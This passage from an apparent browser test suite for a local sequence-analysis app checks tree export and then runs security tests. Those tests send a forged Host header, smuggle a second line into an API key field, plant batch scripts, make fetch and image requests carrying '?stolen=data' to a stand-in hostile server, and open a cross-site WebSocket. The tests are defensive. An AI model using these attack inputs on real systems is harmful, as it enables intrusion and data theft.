            svg = [f for f in os.listdir(out_dir) if f.startswith("Sanger_TreePicture_") and f.endswith(".svg")]
            check("the tree is saved as SVG in the results folder", "Saved:" in page.inner_text("#tree_exp_saved") and len(svg) == 1 and
                  "<svg" in open(os.path.join(out_dir, svg[0]), encoding="utf-8", errors="replace").read(400) and "<script" not in open(os.path.join(out_dir, svg[0]), encoding="utf-8", errors="replace").read())
            page.check("input[name=tree_exp_format][value=tiff]"); idle(800)
            check("for TIFF the size in pixels at 350 dpi is shown", "350 dpi" in page.inner_text("#tree_exp_note") and "pixels" in page.inner_text("#tree_exp_note"))
            with page.expect_download() as dl:
                page.click("#tree_exp_download")
            dpath = os.path.join(tmp, dl.value.suggested_filename); dl.value.save_as(dpath)
            head = open(dpath, "rb").read(4)
            check("the TIFF can be downloaded (" + dl.value.suggested_filename + ")", dpath.endswith("_350dpi.tif") and head in (b"II*\x00", b"MM\x00*"))
            page.fill("#tree_exp_w", "500"); idle(900)
            check("a width outside 3 to 120 cm is reported, not quietly changed", "between 3 and 120" in page.inner_text("#tree_exp_note"))
            page.fill("#tree_exp_w", "100"); page.fill("#tree_exp_h", "100"); idle(500)
            page.evaluate("() => $('#tree_exp_dpi')[0].selectize.setValue('1200')"); idle(900)
            check("a picture too big for memory is refused before it is drawn", "too big" in page.inner_text("#tree_exp_note"))
            n_before = len(os.listdir(out_dir))
            page.click("#tree_exp_save"); idle(1500)
            def no_picture_downloaded():
                try:
                    with page.expect_download(timeout=10000) as dl2:
                        page.click("#tree_exp_download")
                    if dl2.value.failure() is not None:
                        return True
                    return open(dl2.value.path(), "rb").read(4) not in (b"II*\x00", b"MM\x00*")
                except Exception:
                    return True   # no download started
            check("... it is neither saved nor downloaded", len(os.listdir(out_dir)) == n_before and "too big" in page.inner_text("#tree_exp_saved")
                  and no_picture_downloaded())
            page.fill("#tree_exp_w", "17.4"); page.fill("#tree_exp_h", ""); idle(500)
            page.evaluate("() => $('#tree_exp_dpi')[0].selectize.setValue('350')"); idle(900)
            page.locator("#tree_export_card").scroll_into_view_if_needed()
            shot("12c_tree_save_picture", full=False)
            setsel("tree_method", "ml"); idle(500); page.click("#tree_build"); idle(5000)
            check("a maximum-likelihood tree is built", "Maximum likelihood tree of" in page.inner_text("#tree_result .tp-card-title >> nth=0"))
            setsel("tree_method", "upgma"); idle(500); page.check("input[name=tree_refs][value='0']"); idle(600); page.click("#tree_build"); idle(4000)
            check("a UPGMA tree of the samples alone is built, with a note that type strains are missing",
                  "UPGMA tree of" in page.inner_text("#tree_result .tp-card-title >> nth=0") and "Only your own samples" in page.inner_text("#tree_result"))
            page.evaluate("() => { $('#tree_min_shared').data('ionRangeSlider').update({from: 150}); $('#tree_min_shared').trigger('change'); }"); idle(800)
            check("fewer than 300 shared bases shows a STOP sign", "STOP" in page.inner_text("#tree_shared_hint"))

        print("\n== Learn ==")
        nav("learn")
        check("lessons are listed", page.locator("details.tp-lesson").count() >= 10)
        page.click("#learn_body [data-quiz][data-answer='3'] >> nth=0"); idle()
        check("a quiz answer is marked and explained", page.locator("#learn_body .tp-quiz-fb").count() == 1 and "Quiz score" in page.inner_text("#learn_score"))
        shot("09_learn")

        print("\n== Coming back ==")
        nav("run")
        check("the Run page shows the finished run and offers 'Start again'", "Finished" in page.inner_text("#run_progress") and page.locator("#run_start").count() == 1)
        page.reload(); page.wait_for_selector(".tp-hero", state="attached"); idle(2500)
        check("a re-opened tab finds the finished run again", active() == "results" and len(tiles("#results_top")) == 6)
        check("the folders are remembered for next time", page.input_value("#input_dir") != "")
        check("no JavaScript errors on any page", len(problems) == 0)
        if problems: print("       ", problems[:3])

        print("\n== Guards, attacked through the browser ==")
        html = urllib.request.urlopen(url, timeout=5).read().decode("utf-8", "replace")
        check("the page carries the rule 'load code and data from the app itself only'", "Content-Security-Policy" in html and "default-src" in html and "object-src" in html)
        check("the page worked under that rule (nothing was blocked)", len(csp) == 0)
        if csp: print("       ", csp[:2])
        check("the saved NCBI key is not in the page that is sent to the browser", SECRET_KEY not in html and SECRET_KEY not in page.content())
        nav("start")
        check("the Start page only says that a key is saved", "A key is saved" in page.inner_text("#ncbi_key_state") and page.input_value("#ncbi_key") == "")
        req = urllib.request.Request(url, headers={"Host": "evil.example:%d" % APP_PORT})
        other = urllib.request.urlopen(req, timeout=5).read().decode("utf-8", "replace")
        check("a request under another site's name gets the locked page, not the app", "This page is locked" in other and "tp-shell" not in other)
        renv_before = open(env["TAXAPEAK_RENVIRON"]).read()
        page.evaluate("() => Shiny.setInputValue('ncbi_key', 'abc0123456789\\nR_PROFILE_USER=C:/evil.R')"); idle(300)
        page.click("#save_ncbi"); idle()
        check("a key with a hidden second line is refused and the .Renviron file is not touched",
              "does not look like an NCBI API key" in page.inner_text("#ncbi_saved") and open(env["TAXAPEAK_RENVIRON"]).read() == renv_before)
        page.evaluate("() => Shiny.setInputValue('ncbi_key', '')"); idle(300)
        victim = os.path.join(tmp, "victim.bat"); open(victim, "w").write("echo hacked > hacked.txt")
        page.evaluate("(p) => Shiny.setInputValue('open_path', p, {priority: 'event'})", victim); idle(800)
        check("a forged 'open this file' for a script outside the results folder is refused",
              "opens only the documents" in page.inner_text("#shiny-notification-panel"))
        planted = os.path.join(out_dir, "Sanger_planted.bat"); open(planted, "w").write("echo hacked")
        page.evaluate("(p) => Shiny.setInputValue('open_path', p, {priority: 'event'})", planted); idle(800)
        nav("results"); page.click("#res_tab a[data-value=files]"); idle(800)
        check("a script planted inside the results folder is neither listed nor opened",
              "Sanger_planted.bat" not in page.inner_text("#res_files") and page.locator("#shiny-notification-panel .shiny-notification").count() >= 1)

        # another web site, open in the same browser, tries to talk to the app behind the user's back
        evil_dir = os.path.join(tmp, "evil"); os.makedirs(evil_dir)
        open(os.path.join(evil_dir, "index.html"), "w").write("<html><body>another site</body></html>")
        evil = subprocess.Popen([sys.executable, "-m", "http.server", str(EVIL_PORT), "--bind", "127.0.0.1", "--directory", evil_dir],
                                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(1.0)
        attack = """(port) => new Promise((resolve) => {
            const out = {opened: false, closed: false, got: []};
            let ws;
            try { ws = new WebSocket('ws://127.0.0.1:' + port + '/websocket/'); } catch (e) { out.error = String(e); resolve(out); return; }
            ws.onopen = () => { out.opened = true; ws.send(JSON.stringify({method: 'init', data: {'.clientdata_url_search': '', 'ncbi_email': 'x@y.org', 'input_dir': '/'}})); };
            ws.onmessage = (m) => out.got.push(String(m.data).slice(0, 300));
            ws.onclose = () => { out.closed = true; };
            setTimeout(() => { try { ws.close(); } catch (e) {} resolve(out); }, 3500);
        })"""
        blocked = page.evaluate("""(port) => new Promise((resolve) => {
            const out = {violation: false, sent: false};
            document.addEventListener('securitypolicyviolation', () => { out.violation = true; });
            fetch('http://127.0.0.1:' + port + '/index.html?stolen=data', {mode: 'no-cors'}).then(() => { out.sent = true; }).catch(() => {});
            const im = new Image(); im.src = 'http://127.0.0.1:' + port + '/pixel.png?stolen=data';
            setTimeout(() => resolve(out), 1500);
        })""", EVIL_PORT)
        check("the rule is enforced: a page of the app cannot send data to another address", blocked["violation"] and not blocked["sent"])
        page2 = page.context.new_page()
        page2.goto(f"http://127.0.0.1:{EVIL_PORT}/index.html")
        res_evil = page2.evaluate(attack, APP_PORT)
        res_own = page.evaluate(attack, APP_PORT)
        leaked = lambda r: any(('"values"' in g) or ('start_checks' in g) or ('"errors"' in g) for g in r["got"])
        check("control: the same connection from the app's own page is answered (the attack test can see answers)", leaked(res_own))
        check("another web site that connects to the app gets no data and is cut off", res_evil["closed"] and not leaked(res_evil))
        page2.close(); evil.terminate()
        b.close()

    # the start secret: only the browser window that the launcher opened may use the app
    print("\n== Start secret (launcher) ==")
    cfg2 = os.path.join(tmp, "cfg_launch"); os.makedirs(cfg2)
    env2 = dict(env, TAXAPEAK_CONFIG_DIR=cfg2, TAXAPEAK_NO_BROWSER="1", TAXAPEAK_PORT=str(LAUNCH_PORT))
    lcode = ("lib <- file.path('%s', 'library', paste0(R.version$major, '.', sub('\\\\..*$', '', R.version$minor))); "
             "if (dir.exists(lib)) .libPaths(c(lib, .libPaths())); source('%s')") % (ROOT.replace("\\", "/"), os.path.join(ROOT, "setup", "launch.R").replace("\\", "/"))
    launcher = subprocess.Popen([a.rscript, os.path.join(ROOT, "setup", "launch.R")], env=env2, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        running = os.path.join(cfg2, "running.txt")
        for _ in range(120):
            if os.path.exists(running):
                try:
                    urllib.request.urlopen(open(running).read().strip(), timeout=1); break
                except Exception:
                    pass
            time.sleep(0.5)
        good = open(running).read().strip()
        base = f"http://127.0.0.1:{LAUNCH_PORT}/"
        get = lambda u: urllib.request.urlopen(u, timeout=5).read().decode("utf-8", "replace")
        check("the launcher keeps the address with its secret in the user's own profile, not in the TaxaPeak folder",
              "?token=" in good and not os.path.exists(os.path.join(ROOT, "setup", "app_url.txt")))
        check("with the secret the app opens", "tp-shell" in get(good))
        check("without the secret the page is locked", "This page is locked" in get(base) and "tp-shell" not in get(base))
        check("with a wrong secret the page is locked", "This page is locked" in get(base + "?token=" + "0" * 48))
        with sync_playwright() as p:
            b = p.chromium.launch(); pg = b.new_page()
            pg.goto(good); pg.wait_for_selector(".tp-hero")
            pg.wait_for_function("() => { const e = document.getElementById('start_checks'); return e && e.innerText.includes('packages'); }", timeout=30000)
            check("the app works in the window that has the secret", "packages are installed" in pg.inner_text("#start_checks"))
            r = pg.evaluate("""(port) => new Promise((resolve) => {
                const out = {closed: false, got: []}; const ws = new WebSocket('ws://127.0.0.1:' + port + '/websocket/');
                ws.onopen = () => ws.send(JSON.stringify({method: 'init', data: {'.clientdata_url_search': '?token=wrong'}}));
                ws.onmessage = (m) => out.got.push(String(m.data).slice(0, 200)); ws.onclose = () => { out.closed = true; };
                setTimeout(() => resolve(out), 3000); })""", LAUNCH_PORT)
            check("a live connection without the right secret is cut off, even from this computer",
                  r["closed"] and not any('"values"' in g for g in r["got"]))
            b.close()
    finally:
        launcher.terminate()
finally:
    app.terminate(); mock.terminate()
    if ftp: ftp.terminate()

print(f"\n{n_pass} passed, {n_fail} failed")
sys.exit(1 if n_fail else 0)
